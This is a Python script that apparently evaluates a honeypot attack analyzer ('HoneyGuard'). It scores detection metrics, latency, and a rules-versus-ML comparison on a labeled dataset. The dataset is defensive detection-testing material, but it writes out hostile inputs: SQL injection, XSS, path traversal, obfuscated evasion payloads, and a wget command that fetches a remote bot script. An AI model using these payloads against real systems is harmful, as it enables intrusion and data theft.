"""Offline evaluation of the hybrid analyzer against a labeled HTTP/SSH dataset."""

import argparse
import json
import statistics
import sys
import time
from collections import defaultdict
from typing import NamedTuple

from analyzer import analyze_event

BENIGN_LABEL = "Normal / Recon"
PREDICTION_RULE = f'predicted malicious = analyze_event(...)["attack_type"] != "{BENIGN_LABEL}"'

BROWSER_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
SSH_UA = "SSH-2.0-OpenSSH_8.9p1"

STANDARD = "Standard Malicious"
BENIGN = "Benign / Tricky Normal"
EVASION = "Obfuscated / Evasion"
GROUPS = (STANDARD, BENIGN, EVASION)


class Sample(NamedTuple):
    group: str
    label: str
    service: str
    endpoint: str
    payload: str = ""
    user_agent: str = BROWSER_UA
    note: str = ""

    @property
    def is_malicious(self):
        return self.label != BENIGN_LABEL


def http(group, label, endpoint, payload="", user_agent=BROWSER_UA, note=""):
    return Sample(group, label, "HTTP", endpoint, payload, user_agent, note)


def ssh(group, label, command, note=""):
    return Sample(group, label, "SSH", command, command, SSH_UA, note)


DATASET = [
    http(STANDARD, "SQL Injection", "POST /login", "form: username=admin' OR '1'='1&password=x"),
    http(STANDARD, "SQL Injection", "GET /products?id=1 UNION SELECT username,password FROM users"),
    http(STANDARD, "SQL Injection", "GET /item?id=1; DROP TABLE users--"),
    http(STANDARD, "SQL Injection", "GET /item?id=1 AND SLEEP(5)"),
    http(STANDARD, "SQL Injection", "GET /search", "query: q=' OR 1=1 --"),
    http(STANDARD, "XSS", "GET /search?q=<script>alert(1)</script>"),
    http(STANDARD, "XSS", "GET /search", "query: q=<img src=x onerror=alert(document.cookie)>"),
    http(STANDARD, "XSS", "GET /profile?name=<svg onload=alert(1)>"),
    http(STANDARD, "XSS", "POST /comment", 'form: text=<a href="javascript:alert(1)">click</a>'),
    http(STANDARD, "XSS", "GET /search?q=<input autofocus onfocus=prompt(1)>"),
    http(STANDARD, "Path Traversal", "GET /download?file=../../../etc/passwd"),
    http(STANDARD, "Path Traversal", "GET /files?name=..\\..\\..\\windows\\win.ini"),
    http(STANDARD, "Path Traversal", "GET /download", "query: file=%2e%2e%2f%2e%2e%2fetc%2fshadow"),
    ssh(STANDARD, "Path Traversal", "cat ../../etc/shadow"),
    http(STANDARD, "Command Injection", "GET /ping?host=127.0.0.1;cat /etc/passwd"),
    http(STANDARD, "Command Injection", "POST /api/exec", "body: cmd=127.0.0.1 && whoami"),
    http(STANDARD, "Command Injection", "GET /ping?host=8.8.8.8|id"),
    ssh(STANDARD, "Command Injection", "wget http://203.0.113.66/bot.sh -O /tmp/b.sh"),
    ssh(STANDARD, "Command Injection", "uname -a; id"),
    http(STANDARD, "Directory Probing", "GET /.env"),
    http(STANDARD, "Directory Probing", "GET /.git/config"),
    http(STANDARD, "Directory Probing", "GET /wp-admin/"),
    http(STANDARD, "Directory Probing", "GET /phpmyadmin/"),
    http(STANDARD, "Directory Probing", "GET /server-status"),
    http(STANDARD, "Credential Access", "POST /login", "form: username=admin&password=admin"),
    http(STANDARD, "Credential Access", "POST /login", "form: username=root&password=123456",
         "Mozilla/4.0 (Hydra)"),
    http(STANDARD, "Credential Access", "POST /", "form: email=ops@example.com&pass=Summer2026"),
    http(STANDARD, "Automated Scanning", "GET /", user_agent="sqlmap/1.7.2#stable (https://sqlmap.org)"),
    http(STANDARD, "Automated Scanning", "GET /robots.txt", user_agent="Mozilla/5.0 (compatible; Nmap Scripting Engine)"),
    http(STANDARD, "Automated Scanning", "GET /index.php", user_agent="masscan/1.3 (https://github.com/robertdavidgraham/masscan)"),

    http(BENIGN, BENIGN_LABEL, "GET /"),
    http(BENIGN, BENIGN_LABEL, "GET /about"),
    http(BENIGN, BENIGN_LABEL, "GET /products?id=12"),
    http(BENIGN, BENIGN_LABEL, "GET /search?q=python+tutorial"),
    http(BENIGN, BENIGN_LABEL, "GET /pricing?q=select+your+plan", note="SQL keyword 'select'"),
    http(BENIGN, BENIGN_LABEL, "POST /contact", "form: name=Ana&message=I will drop by tomorrow to update the table",
         note="SQL keywords 'drop' and 'table'"),
    http(BENIGN, BENIGN_LABEL, "GET /search?q=cat+photo", note="shell command 'cat'"),
    http(BENIGN, BENIGN_LABEL, "GET /search?q=funny+cats+|+best+of+2026", note="pipe character"),
    http(BENIGN, BENIGN_LABEL, "GET /shows?title=Tom+%26+Jerry", note="ampersand"),
    http(BENIGN, BENIGN_LABEL, "GET /faq?q=how+to+reset+my+password", note="word 'password'"),
    http(BENIGN, BENIGN_LABEL, "GET /search?q=who+am+i+quiz", note="phrase close to 'whoami'"),
    http(BENIGN, BENIGN_LABEL, "GET /music?q=Rock+%27n%27+Roll+and+blues", note="quotes followed by 'and'"),
    http(BENIGN, BENIGN_LABEL, "GET /docs/javascript-tutorial", note="word 'javascript'"),
    http(BENIGN, BENIGN_LABEL, "GET /health?q=how+much+sleep+(8+hours)", note="'sleep(' looks like a SQL time function"),
    http(BENIGN, BENIGN_LABEL, "POST /comment", "form: text=Great article -- thanks!", note="'--' looks like a SQL comment"),
    http(BENIGN, BENIGN_LABEL, "GET /blog/configuring-nginx-reverse-proxy", note="path prefix '/config'"),
    http(BENIGN, BENIGN_LABEL, "GET /api/items?page=3&limit=20"),
    http(BENIGN, BENIGN_LABEL, "GET /products/shoes?color=blue&size=42"),
    http(BENIGN, BENIGN_LABEL, "GET /static/css/main.css"),
    ssh(BENIGN, BENIGN_LABEL, "ls -la"),
    ssh(BENIGN, BENIGN_LABEL, "pwd"),
    ssh(BENIGN, BENIGN_LABEL, "uptime"),

    http(EVASION, "SQL Injection", "GET /login?user=admin%2527%2520OR%25201%253D1", note="double URL encoding"),
    http(EVASION, "SQL Injection", "GET /products?id=1 UN/**/ION SE/**/LECT password FROM users",
         note="inline SQL comments"),
    http(EVASION, "SQL Injection", "GET /item?id=1%09UnIoN%0aSeLeCt%091,2", note="mixed case with tab/newline"),
    http(EVASION, "SQL Injection", "GET /login?user=admin'||'1'='1", note="string concatenation operator"),
    http(EVASION, "XSS", "GET /search?q=%26lt%3BScRiPt%26gt%3Balert(1)%26lt%3B/sCrIpT%26gt%3B",
         note="mixed case with HTML entities"),
    http(EVASION, "XSS", "GET /search?q=<svg/onanimationstart=eval(atob('YWxlcnQoMSk='))>",
         note="unlisted event handler with base64"),
    ssh(EVASION, "Command Injection", "echo d2hvYW1p | base64 -d | sh", note="base64-encoded command"),
    ssh(EVASION, "Command Injection", "python3 -c 'import os;os.system(\"id\")'", note="interpreter one-liner"),
    http(EVASION, "Command Injection", "GET /ping?host=127.0.0.1%0aid", note="newline command separator"),
    http(EVASION, "Path Traversal", "GET /download?file=..%c0%af..%c0%afetc%c0%afpasswd", note="overlong UTF-8 slash"),
    http(EVASION, "Directory Probing", "GET /.aws/credentials", note="uncommon sensitive path"),
    http(EVASION, "Directory Probing", "GET /actuator/env", note="uncommon sensitive path"),
]


def evaluate_sample(sample, repeat, use_ml=True):
    timings = []
    for _ in range(repeat):
        start = time.perf_counter()
        result = analyze_event(sample.service, sample.endpoint, sample.payload, sample.user_agent, use_ml=use_ml)
        timings.append((time.perf_counter() - start) * 1000)
    predicted_malicious = result["attack_type"] != BENIGN_LABEL
    return {
        "group": sample.group,
        "label": sample.label,
        "service": sample.service,
        "endpoint": sample.endpoint,
        "payload": sample.payload,
        "note": sample.note,
        "is_malicious": sample.is_malicious,
        "predicted_malicious": predicted_malicious,
        "predicted_type": result["attack_type"],
        "risk_score": result["risk_score"],
        "correct": predicted_malicious == sample.is_malicious,
        "latency_ms": statistics.fmean(timings),
    }


def ratio(numerator, denominator):
    return numerator / denominator if denominator else 0.0


def binary_metrics(results):
    tp = sum(r["is_malicious"] and r["predicted_malicious"] for r in results)
    fp = sum(not r["is_malicious"] and r["predicted_malicious"] for r in results)
    tn = sum(not r["is_malicious"] and not r["predicted_malicious"] for r in results)
    fn = sum(r["is_malicious"] and not r["predicted_malicious"] for r in results)
    precision = ratio(tp, tp + fp)
    recall = ratio(tp, tp + fn)
    return {
        "tp": tp, "fp": fp, "tn": tn, "fn": fn,
        "accuracy": ratio(tp + tn, len(results)),
        "precision": precision,
        "recall": recall,
        "f1_score": ratio(2 * precision * recall, precision + recall),
        "false_positive_rate": ratio(fp, fp + tn),
    }


def group_breakdown(results):
    breakdown = {}
    for group in GROUPS:
        rows = [r for r in results if r["group"] == group]
        flagged = sum(r["predicted_malicious"] for r in rows)
        metric = "false_positive_rate" if group == BENIGN else "recall"
        breakdown[group] = {"samples": len(rows), "flagged": flagged, "metric": metric, "value": ratio(flagged, len(rows))}
    return breakdown


def category_breakdown(results):
    rows_by_label = defaultdict(list)
    for r in results:
        rows_by_label[r["label"]].append(r)
    return {
        label: {
            "samples": len(rows),
            "binary_correct": sum(r["correct"] for r in rows),
            "exact_type_match": sum(r["predicted_type"] == label for r in rows),
            "binary_accuracy": ratio(sum(r["correct"] for r in rows), len(rows)),
            "exact_type_accuracy": ratio(sum(r["predicted_type"] == label for r in rows), len(rows)),
        }
        for label, rows in sorted(rows_by_label.items(), key=lambda item: (item[0] == BENIGN_LABEL, item[0]))
    }


def percentile(values, pct):
    ordered = sorted(values)
    index = max(0, min(len(ordered) - 1, round(pct / 100 * len(ordered) + 0.5) - 1))
    return ordered[index]


def latency_stats(results):
    values = [r["latency_ms"] for r in results]
    return {
        "mean_ms": statistics.fmean(values),
        "median_ms": statistics.median(values),
        "p95_ms": percentile(values, 95),
        "min_ms": min(values),
        "max_ms": max(values),
    }


def print_table(title, headers, rows):
    widths = [max(len(str(cell)) for cell in column) for column in zip(headers, *rows)]
    separator = "+" + "+".join("-" * (width + 2) for width in widths) + "+"

    def line(cells):
        return "| " + " | ".join(
            str(cell).ljust(width) if index == 0 else str(cell).rjust(width)
            for index, (cell, width) in enumerate(zip(cells, widths))
        ) + " |"

    print(f"\n{title}")
    print(separator)
    print(line(headers))
    print(separator)
    for row in rows:
        print(line(row))
    print(separator)


def pct(value):
    return f"{value * 100:.1f}%"


def shorten(text, limit=70):
    text = " ".join(text.split())
    return text if len(text) <= limit else text[: limit - 3] + "..."


def describe(r):
    request = r["endpoint"] if r["service"] == "SSH" or not r["payload"] else f"{r['endpoint']}  {r['payload']}"
    note = f" ({r['note']})" if r["note"] else ""
    return f"[{r['service']}] {shorten(request)}{note}"


def print_report(summary, results):
    print(f"HoneyGuard Analyzer Evaluation: {len(results)} samples, {summary['repeat']} timed run(s) per sample")
    print(f"Prediction rule: {PREDICTION_RULE}")

    m = summary["overall"]
    print_table("Overall Binary Metrics", ["Metric", "Value"], [
        ["True Positives (TP)", m["tp"]],
        ["False Positives (FP)", m["fp"]],
        ["True Negatives (TN)", m["tn"]],
        ["False Negatives (FN)", m["fn"]],
        ["Accuracy", pct(m["accuracy"])],
        ["Precision", pct(m["precision"])],
        ["Recall", pct(m["recall"])],
        ["F1-Score", pct(m["f1_score"])],
        ["False Positive Rate", pct(m["false_positive_rate"])],
    ])

    print_table("Breakdown by Group", ["Group", "Samples", "Flagged", "Metric", "Value"], [
        [group, g["samples"], g["flagged"], "FPR" if g["metric"] == "false_positive_rate" else "Recall", pct(g["value"])]
        for group, g in summary["groups"].items()
    ])

    print_table(
        "Per-Category Detection Accuracy",
        ["Category", "Samples", "Binary Correct", "Binary Acc", "Exact Type", "Exact Acc"],
        [
            [label, c["samples"], c["binary_correct"], pct(c["binary_accuracy"]),
             c["exact_type_match"], pct(c["exact_type_accuracy"])]
            for label, c in summary["categories"].items()
        ],
    )

    lat = summary["latency"]
    print_table("Latency Stats (per analyze_event call)", ["Statistic", "Milliseconds"], [
        [name, f"{lat[key]:.4f}"]
        for name, key in (("Mean", "mean_ms"), ("Median", "median_ms"), ("p95", "p95_ms"),
                          ("Min", "min_ms"), ("Max", "max_ms"))
    ])

    for title, kind in (("Missed Attacks (FN)", "fn"), ("False Alarms (FP)", "fp")):
        rows = [r for r in results if not r["correct"] and (r["is_malicious"] == (kind == "fn"))]
        print(f"\n{title}: {len(rows)}")
        for r in rows:
            print(f"  - expected {r['label']}, got {r['predicted_type']} (risk {r['risk_score']}): {describe(r)}")


def build_summary(results, repeat):
    return {
        "dataset_size": len(results),
        "repeat": repeat,
        "prediction_rule": PREDICTION_RULE,
        "overall": binary_metrics(results),
        "groups": group_breakdown(results),
        "categories": category_breakdown(results),
        "latency": latency_stats(results),
        "false_negatives": [r for r in results if r["is_malicious"] and not r["predicted_malicious"]],
        "false_positives": [r for r in results if not r["is_malicious"] and r["predicted_malicious"]],
    }


def run_mode(repeat, use_ml):
    for sample in DATASET:
        analyze_event(sample.service, sample.endpoint, sample.payload, sample.user_agent, use_ml=use_ml)
    results = [evaluate_sample(sample, repeat, use_ml) for sample in DATASET]
    return build_summary(results, repeat), results


def ablation_metrics(summary):
    overall, groups = summary["overall"], summary["groups"]
    return {
        "accuracy": overall["accuracy"],
        "precision": overall["precision"],
        "recall": overall["recall"],
        "f1_score": overall["f1_score"],
        "standard_recall": groups[STANDARD]["value"],
        "evasion_recall": groups[EVASION]["value"],
        "benign_fpr": groups[BENIGN]["value"],
        "mean_latency_ms": summary["latency"]["mean_ms"],
    }


ABLATION_ROWS = (
    ("Accuracy", "accuracy"),
    ("Precision", "precision"),
    ("Recall", "recall"),
    ("F1-Score", "f1_score"),
    ("Standard Malicious Recall", "standard_recall"),
    ("Obfuscated / Evasion Recall", "evasion_recall"),
    ("Benign FPR", "benign_fpr"),
    ("Mean Latency (ms)", "mean_latency_ms"),
)


def print_comparison(rule_metrics, hybrid_metrics, deltas, repeat):
    print(f"HoneyGuard Ablation Study: {len(DATASET)} samples, {repeat} timed run(s) per sample")
    print(f"Prediction rule: {PREDICTION_RULE}")

    rows = []
    for name, key in ABLATION_ROWS:
        if key == "mean_latency_ms":
            cells = [f"{rule_metrics[key]:.4f}", f"{hybrid_metrics[key]:.4f}", f"{deltas[key]:+.4f}"]
        else:
            cells = [pct(rule_metrics[key]), pct(hybrid_metrics[key]), f"{deltas[key] * 100:+.1f} pp"]
        rows.append([name, *cells])
    print_table("Rule-Based Only vs Hybrid (Rules + ML)", ["Metric", "Rule-Based Only", "Hybrid (Rules + ML)", "Delta"], rows)


def run_comparison(repeat):
    rule_summary, _ = run_mode(repeat, use_ml=False)
    hybrid_summary, hybrid_results = run_mode(repeat, use_ml=True)
    rule_metrics, hybrid_metrics = ablation_metrics(rule_summary), ablation_metrics(hybrid_summary)
    deltas = {key: hybrid_metrics[key] - rule_metrics[key] for key in rule_metrics}

    print_comparison(rule_metrics, hybrid_metrics, deltas, repeat)
    for title, kind in (("Hybrid Missed Attacks (FN)", "fn"), ("Hybrid False Alarms (FP)", "fp")):
        rows = [r for r in hybrid_results if not r["correct"] and (r["is_malicious"] == (kind == "fn"))]
        print(f"\n{title}: {len(rows)}")
        for r in rows:
            print(f"  - expected {r['label']}, got {r['predicted_type']} (risk {r['risk_score']}): {describe(r)}")

    return {
        "mode": "compare",
        "dataset_size": len(DATASET),
        "repeat": repeat,
        "prediction_rule": PREDICTION_RULE,
        "rule_based": {"metrics": rule_metrics, "summary": rule_summary},
        "hybrid": {"metrics": hybrid_metrics, "summary": hybrid_summary},
        "deltas": deltas,
    }


def main(argv=None):
    parser = argparse.ArgumentParser(description="Evaluate the HoneyGuard analyzer on a labeled dataset.")
    parser.add_argument("--json", metavar="PATH", help="export the evaluation summary as JSON")
    parser.add_argument("--repeat", type=int, default=20, help="timed runs per sample for latency (default: 20)")
    parser.add_argument("--compare", action="store_true",
                        help="ablation study: rule-based only vs hybrid (rules + ML) on the same dataset")
    args = parser.parse_args(argv)
    if args.repeat < 1:
        parser.error("--repeat must be at least 1")

    if args.compare:
        summary = run_comparison(args.repeat)
    else:
        summary, results = run_mode(args.repeat, use_ml=True)
        print_report(summary, results)

    if args.json:
        with open(args.json, "w", encoding="utf-8") as handle:
            json.dump(summary, handle, indent=2)
        print(f"\nJSON summary written to {args.json}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
